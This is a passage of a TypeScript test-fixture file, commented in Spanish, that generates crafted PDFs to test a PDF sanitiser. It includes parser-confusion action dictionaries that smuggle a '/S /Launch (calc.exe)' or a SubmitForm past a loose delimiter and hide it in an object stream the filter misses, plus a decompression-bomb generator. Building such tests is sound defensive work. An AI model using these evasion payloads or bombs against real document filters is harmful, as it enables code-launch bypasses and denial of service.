    const link = add(`<< /Type /Annot /Subtype /Link /Rect [72 700 200 712] /Border [0 0 0] /A << /S /URI /URI (https://example.com/${i}) >> >>`);
    kids.push(add(`<< /Type /Page /Parent ${pagesRef} 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 ${font} 0 R >> >> /Contents ${content} 0 R /Annots [${link} 0 R] >>`));
  }
  objects[catalog - 1] = Buffer.from(`<< /Type /Catalog /Pages ${pagesRef} 0 R >>`, 'latin1');
  objects[pagesRef - 1] = Buffer.from(`<< /Type /Pages /Kids [${kids.map((k) => `${k} 0 R`).join(' ')}] /Count ${pages} >>`, 'latin1');
  let pdf = Buffer.from('%PDF-1.4\n%\xe2\xe3\xcf\xd3\n', 'latin1');
  const offsets: number[] = [];
  objects.forEach((body, i) => {
    offsets.push(pdf.length);
    pdf = Buffer.concat([pdf, Buffer.from(`${i + 1} 0 obj\n`, 'latin1'), body, Buffer.from('\nendobj\n', 'latin1')]);
  });
  const xrefAt = pdf.length;
  const table = `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${offsets.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`).join('')}`;
  return Buffer.concat([pdf, Buffer.from(`${table}trailer\n<< /Size ${objects.length + 1} /Root ${catalog} 0 R /Info ${info} 0 R >>\nstartxref\n${xrefAt}\n%%EOF\n`, 'latin1')]);
}

/** Un PDF común con las posiciones de la tabla corridas unos bytes (pasa en muchos generadores; pdf.js lo repara). */
export function shiftedXrefPdf(): Buffer {
  const text = plainPdf().toString('latin1');
  return Buffer.from(text.replace(/(\d{10}) 00000 n/g, (_m, off: string) => `${String(Number(off) + 3).padStart(10, '0')} 00000 n`), 'latin1');
}

/**
 * Cómo usa una función el `Buffer` de un archivo, sin medir el reloj: cuántas búsquedas (`indexOf`, `lastIndexOf`)
 * hace sobre él y el texto más largo que saca de él (`toString`), también desde una vista del mismo archivo.
 */
export function observeBufferUse<T>(content: Buffer, fn: () => T): { result: T; searches: number; largestText: number } {
  const proto = Buffer.prototype as unknown as Record<string, (...args: unknown[]) => unknown>;
  type Method = (...args: unknown[]) => unknown;
  const original: Record<'indexOf' | 'lastIndexOf' | 'toString', Method> = { indexOf: proto.indexOf, lastIndexOf: proto.lastIndexOf, toString: proto.toString };
  let searches = 0;
  let largestText = 0;
  const sameFile = (self: unknown) => (self as Buffer).buffer === content.buffer;
  proto.indexOf = function (this: Buffer, ...args: unknown[]) {
    if (sameFile(this)) searches++;
    return original.indexOf.apply(this, args);
  };
  proto.lastIndexOf = function (this: Buffer, ...args: unknown[]) {
    if (sameFile(this)) searches++;
    return original.lastIndexOf.apply(this, args);
  };
  proto.toString = function (this: Buffer, ...args: unknown[]) {
    const text = original.toString.apply(this, args) as string;
    if (sameFile(this)) largestText = Math.max(largestText, text.length);
    return text;
  };
  try {
    return { result: fn(), searches, largestText };
  } finally {
    Object.assign(proto, original);
  }
}

/** El PDF de U3 del revisor: miles de objetos con diccionarios de 16 claves. */
export function manyKeysPdf(objects: number, keys = 16): Buffer {
  const body = `<< ${Array.from({ length: keys }, (_, k) => `/K${k} ${k}`).join(' ')} >>`;
  const parts = ['%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [] /Count 0 >>\nendobj\n'];
  for (let i = 0; i < objects; i++) parts.push(`${i + 3} 0 obj\n${body}\nendobj\n`);
  parts.push('trailer\n<< /Root 1 0 R >>\n%%EOF\n');
  return Buffer.from(parts.join(''), 'latin1');
}

/** U1: una llave (u otro símbolo suelto) que pdf.js toma como el valor de `/Z`, y después un `/S /Launch` que gana. */
export const LOOSE_DELIMITER_ACTIONS = {
  brace: '<< /S /GoTo /D [3 0 R /Fit] /Z { /S /Launch /F (calc.exe) >>',
  closeBrace: '<< /S /GoTo /D [3 0 R /Fit] /Z } /S /Launch /F (calc.exe) >>',
  paren: '<< /S /GoTo /D [3 0 R /Fit] /Z ) /S /Launch /F (calc.exe) >>',
  angle: '<< /S /GoTo /D [3 0 R /Fit] /Z > /S /Launch /F (calc.exe) >>',
  bracket: '<< /S /GoTo /D [3 0 R /Fit] /Z ] /S /Launch /F (calc.exe) >>',
  submit: '<< /S /GoTo /D [3 0 R /Fit] /Z { /S /SubmitForm /F << /FS /URL /F (http://example.com/x) >> >>',
} as const;

/** Un documento con todo en un flujo de objetos (la barrera no lo ve): la acción va como `/OpenAction` o en un marcador. */
export function looseDelimiterPdf(action: string, place: 'openaction' | 'outline'): Buffer {
  const pages: Array<[number, string]> = [
    [2, '<< /Type /Pages /Kids [3 0 R] /Count 1 >>'],
    [3, '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >>'],
  ];
  const objs: Array<[number, string]> =
    place === 'openaction'
      ? [[1, `<< /Type /Catalog /Pages 2 0 R /OpenAction ${action} >>`], ...pages]
      : [
          [1, '<< /Type /Catalog /Pages 2 0 R /Outlines 4 0 R >>'],
          ...pages,
          [4, '<< /Type /Outlines /First 5 0 R /Last 5 0 R /Count 1 >>'],
          [5, `<< /Title (Abrir) /Parent 4 0 R /A ${action} >>`],
        ];
  let header = '';
  let body = '';
  objs.forEach(([n, text]) => {
    header += `${n} ${body.length} `;
    body += `${text}\n`;
  });
  header += '\n';
  return reviewerObjectStreamPdf({ top: [], content: header + body, first: header.length, n: objs.length, entries: objs.map(([n], i) => [n, i]) });
}

/**
 * Un PDF chico cuyo flujo de contenido se descomprime a `decodedBytes` de espacios (una bomba de descompresión). El
 * flujo se comprime de a pedazos de 1 MB: el armado no necesita tener entero lo descomprimido.
 */
export async function decompressionBombPdf(decodedBytes: number, filterEntry = '/Filter /FlateDecode'): Promise<Buffer> {
  const deflate = createDeflate({ level: 9 });
  const parts: Buffer[] = [];
  deflate.on('data', (chunk: Buffer) => parts.push(chunk));
  const done = new Promise<void>((resolve, reject) => deflate.on('end', resolve).on('error', reject));
  const chunk = Buffer.alloc(1024 * 1024, 0x20);
  for (let left = decodedBytes; left > 0; left -= chunk.length) {
    if (!deflate.write(left >= chunk.length ? chunk : chunk.subarray(0, left))) await new Promise((r) => deflate.once('drain', r));
  }
  deflate.end();
  await done;
  const packed = Buffer.concat(parts);
  return Buffer.concat([
    Buffer.from(
      `%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n` +
        `3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R >>\nendobj\n4 0 obj\n<< /Length ${packed.length} ${filterEntry} >>\nstream\n`,
      'latin1',
    ),
    packed,
    Buffer.from('\nendstream\nendobj\ntrailer\n<< /Root 1 0 R /Size 5 >>\n%%EOF\n', 'latin1'),
  ]);
}
